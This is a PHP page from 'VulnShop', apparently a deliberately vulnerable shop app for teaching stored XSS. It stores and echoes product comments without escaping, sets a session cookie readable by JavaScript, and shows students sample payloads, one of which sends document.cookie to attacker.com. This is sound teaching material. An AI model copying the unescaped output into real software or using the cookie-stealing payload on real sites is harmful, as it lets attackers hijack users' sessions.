<?php
require_once 'products.php';

// Set PHPSSID cookie if not already set (for XSS cookie theft demonstration)
if (!isset($_COOKIE['PHPSSID'])) {
    // Generate a random session ID
    $randomSessionId = bin2hex(random_bytes(16)); // 32 character hex string
    // Set cookie for 7 days, accessible via JavaScript (no HttpOnly flag for XSS demo)
    setcookie('PHPSSID', $randomSessionId, time() + (7 * 24 * 60 * 60), '/', '', false, false);
    $_COOKIE['PHPSSID'] = $randomSessionId; // Make it available immediately
}

$id = isset($_GET['id']) ? (int)$_GET['id'] : 0;

if (!isset($products[$id])) {
    http_response_code(404);
    echo "Product not found.";
    exit;
}

$product = $products[$id];

// Simple file-based comment storage (per product)
$commentsFile = __DIR__ . '/comments_' . $product['id'] . '.txt';

// Handle new comment submission (no sanitization)
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = isset($_POST['username']) ? trim($_POST['username']) : 'Anonymous';
    $comment = isset($_POST['comment']) ? trim($_POST['comment']) : '';

    // Allow empty username but require some comment text
    if ($comment !== '') {
        // INTENTIONALLY VULNERABLE: no escaping, stored as-is
        // Format: username|||comment\n
        $line = $username . '|||' . $comment . "\n";
        file_put_contents($commentsFile, $line, FILE_APPEND | LOCK_EX);
    }

    // Redirect back to avoid form resubmission warnings
    header('Location: product.php?id=' . $product['id']);
    exit;
}

// Load existing comments
$comments = [];
if (file_exists($commentsFile)) {
    $lines = file($commentsFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    foreach ($lines as $line) {
        $parts = explode('|||', $line, 2);
        $comments[] = [
            'username' => $parts[0],
            'comment'  => isset($parts[1]) ? $parts[1] : '',
        ];
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>VulnShop - <?php echo $product['name']; ?></title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            margin: 0;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
        }
        header {
            background: rgba(255, 255, 255, 0.95);
            backdrop-filter: blur(10px);
            color: #333;
            padding: 20px 30px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
        }
        header h1 {
            margin: 0;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
            font-size: 28px;
        }
        header h1 a {
            text-decoration: none;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }
        .header-right {
            display: flex;
            gap: 15px;
            align-items: center;
        }
        .admin-link {
            padding: 8px 16px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: #fff;
            text-decoration: none;
            border-radius: 6px;
            font-weight: 500;
            transition: transform 0.2s;
        }
        .admin-link:hover {
            transform: translateY(-2px);
            box-shadow: 0 4px 8px rgba(0,0,0,0.2);
        }
        .back-link {
            color: #667eea;
            text-decoration: none;
            font-weight: 500;
        }
        .back-link:hover {
            text-decoration: underline;
        }
        .container {
            padding: 40px 30px;
            max-width: 1000px;
            margin: 0 auto;
        }
        .product-wrapper {
            display: flex;
            gap: 40px;
            background: rgba(255, 255, 255, 0.95);
            border-radius: 12px;
            box-shadow: 0 8px 25px rgba(0,0,0,0.15);
            padding: 30px;
            margin-bottom: 30px;
        }
        .product-wrapper img {
            width: 320px;
            height: 320px;
            object-fit: cover;
            border-radius: 8px;
            box-shadow: 0 4px 12px rgba(0,0,0,0.1);
        }
        .product-details {
            flex: 1;
        }
        .product-details h2 {
            margin-top: 0;
            font-size: 32px;
            color: #333;
            margin-bottom: 15px;
        }
        .product-details p {
            color: #666;
            line-height: 1.8;
            font-size: 16px;
            margin-bottom: 20px;
        }
        .price {
            font-size: 36px;
            font-weight: bold;
            color: #667eea;
            margin: 20px 0;
        }
        .buy-button {
            display: inline-block;
            padding: 14px 28px;
            background: linear-gradient(135deg, #28a745 0%, #20c997 100%);
            color: #fff;
            text-decoration: none;
            border-radius: 8px;
            font-weight: 600;
            transition: transform 0.2s;
            box-shadow: 0 4px 12px rgba(40, 167, 69, 0.3);
        }
        .buy-button:hover {
            transform: translateY(-2px);
            box-shadow: 0 6px 16px rgba(40, 167, 69, 0.4);
        }
        .comments-section {
            background: rgba(255, 255, 255, 0.95);
            border-radius: 12px;
            box-shadow: 0 8px 25px rgba(0,0,0,0.15);
            padding: 30px;
        }
        .comments-section h3 {
            margin-top: 0;
            font-size: 28px;
            color: #333;
            margin-bottom: 10px;
        }
        .comments-section > p {
            color: #666;
            margin-bottom: 25px;
        }
        .comment-form label {
            display: block;
            margin-top: 15px;
            font-weight: 600;
            color: #333;
            margin-bottom: 5px;
        }
        .comment-form input[type="text"],
        .comment-form textarea {
            width: 100%;
            padding: 12px;
            margin-top: 5px;
            box-sizing: border-box;
            border: 2px solid #e9ecef;
            border-radius: 6px;
            font-family: inherit;
            font-size: 14px;
            transition: border-color 0.3s;
        }
        .comment-form input[type="text"]:focus,
        .comment-form textarea:focus {
            outline: none;
            border-color: #667eea;
        }
        .comment-form textarea {
            min-height: 120px;
            resize: vertical;
        }
        .comment-form button {
            margin-top: 15px;
            padding: 12px 24px;
            cursor: pointer;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: #fff;
            border: none;
            border-radius: 6px;
            font-weight: 600;
            font-size: 16px;
            transition: transform 0.2s;
        }
        .comment-form button:hover {
            transform: translateY(-2px);
            box-shadow: 0 4px 12px rgba(102, 126, 234, 0.4);
        }
        .comment-list {
            margin-top: 30px;
        }
        .comment-item {
            padding: 20px;
            border-bottom: 2px solid #f0f0f0;
            transition: background 0.3s;
        }
        .comment-item:last-child {
            border-bottom: none;
        }
        .comment-item:hover {
            background: #f8f9fa;
            border-radius: 8px;
        }
        .comment-username {
            font-weight: bold;
            font-size: 18px;
            margin-bottom: 10px;
            color: #333;
        }
        .comment-text {
            white-space: pre-wrap;
            color: #555;
            line-height: 1.6;
            padding: 15px;
            background: #f8f9fa;
            border-radius: 6px;
            border-left: 4px solid #667eea;
        }
        .xss-note {
            margin-top: 15px;
            padding: 15px;
            font-size: 13px;
            color: #856404;
            background: #fff3cd;
            border: 2px solid #ffc107;
            border-radius: 6px;
        }
        .xss-note strong {
            display: block;
            margin-bottom: 5px;
        }
        .cookie-display {
            background: #e7f3ff;
            border: 2px solid #2196F3;
            border-radius: 8px;
            padding: 15px;
            margin: 20px 0;
            font-family: 'Courier New', monospace;
        }
        .cookie-display strong {
            display: block;
            margin-bottom: 8px;
            color: #1976D2;
            font-size: 14px;
        }
        .cookie-value {
            background: #fff;
            padding: 10px;
            border-radius: 4px;
            border: 1px solid #90CAF9;
            word-break: break-all;
            color: #333;
            font-size: 13px;
        }
    </style>
</head>
<body>
<header>
    <h1><a href="index.php">VulnShop</a></h1>
    <div class="header-right">
        <a href="index.php" class="back-link">← Back to Products</a>
        <a href="admin.php" class="admin-link">🔐 Admin Panel</a>
    </div>
</header>

<div class="container">
    <div class="product-wrapper">
        <div>
            <img src="<?php echo $product['image']; ?>" alt="Product image">
        </div>
        <div class="product-details">
            <h2><?php echo $product['name']; ?></h2>
            <p><?php echo $product['description']; ?></p>
            <div class="price">$<?php echo number_format($product['price'], 2); ?></div>
            <a href="#" class="buy-button">Fake Buy Button</a>
        </div>
    </div>

    <div class="comments-section">
        <h3>Comments</h3>
        <p>Leave a review or comment about this product.</p>

        <form class="comment-form" method="POST" action="product.php?id=<?php echo $product['id']; ?>">
            <label for="username">Name (optional)</label>
            <input type="text" name="username" id="username" placeholder="Your name">

            <label for="comment">Comment</label>
            <textarea name="comment" id="comment" rows="4" placeholder="Your comment here..."></textarea>

            <button type="submit">Submit Comment</button>

            <div class="xss-note">
                This comment system is intentionally vulnerable. Students can test payloads like:
                &lt;script&gt;alert('Stored XSS')&lt;/script&gt;
            </div>
        </form>

        <div class="cookie-display">
            <strong>🍪 Current Session Cookie (PHPSSID):</strong>
            <div class="cookie-value">
                <?php echo isset($_COOKIE['PHPSSID']) ? htmlspecialchars($_COOKIE['PHPSSID']) : 'Not set'; ?>
            </div>
            <div style="margin-top: 10px; font-size: 12px; color: #666;">
                <strong>💡 XSS Cookie Theft Demo:</strong> Try injecting this payload in a comment to steal the cookie:<br>
                <code style="background: #fff; padding: 5px; border-radius: 4px; display: inline-block; margin-top: 5px;">
                    &lt;script&gt;alert('Cookie: ' + document.cookie);&lt;/script&gt;
                </code><br>
                <code style="background: #fff; padding: 5px; border-radius: 4px; display: inline-block; margin-top: 5px;">
                    &lt;script&gt;new Image().src='http://attacker.com/steal.php?cookie='+document.cookie;&lt;/script&gt;
                </code>
            </div>
        </div>

        <div class="comment-list">
            <?php if (empty($comments)): ?>
                <p>No comments yet. Be the first!</p>
            <?php else: ?>
                <?php foreach ($comments as $c): ?>
                    <div class="comment-item">
                        <div class="comment-username">
                            <!-- INTENTIONALLY VULNERABLE: stored XSS (no escaping) -->
                            <?php echo $c['username']; ?>
                        </div>
                        <div class="comment-text">
                            <!-- INTENTIONALLY VULNERABLE: stored XSS (no escaping) -->
                            <?php echo $c['comment']; ?>
                            <!-- Once stored, this will execute for all visitors. -->
                        </div>
                    </div>
                <?php endforeach; ?>
            <?php endif; ?>
        </div>
    </div>
</div>
</body>
</html>

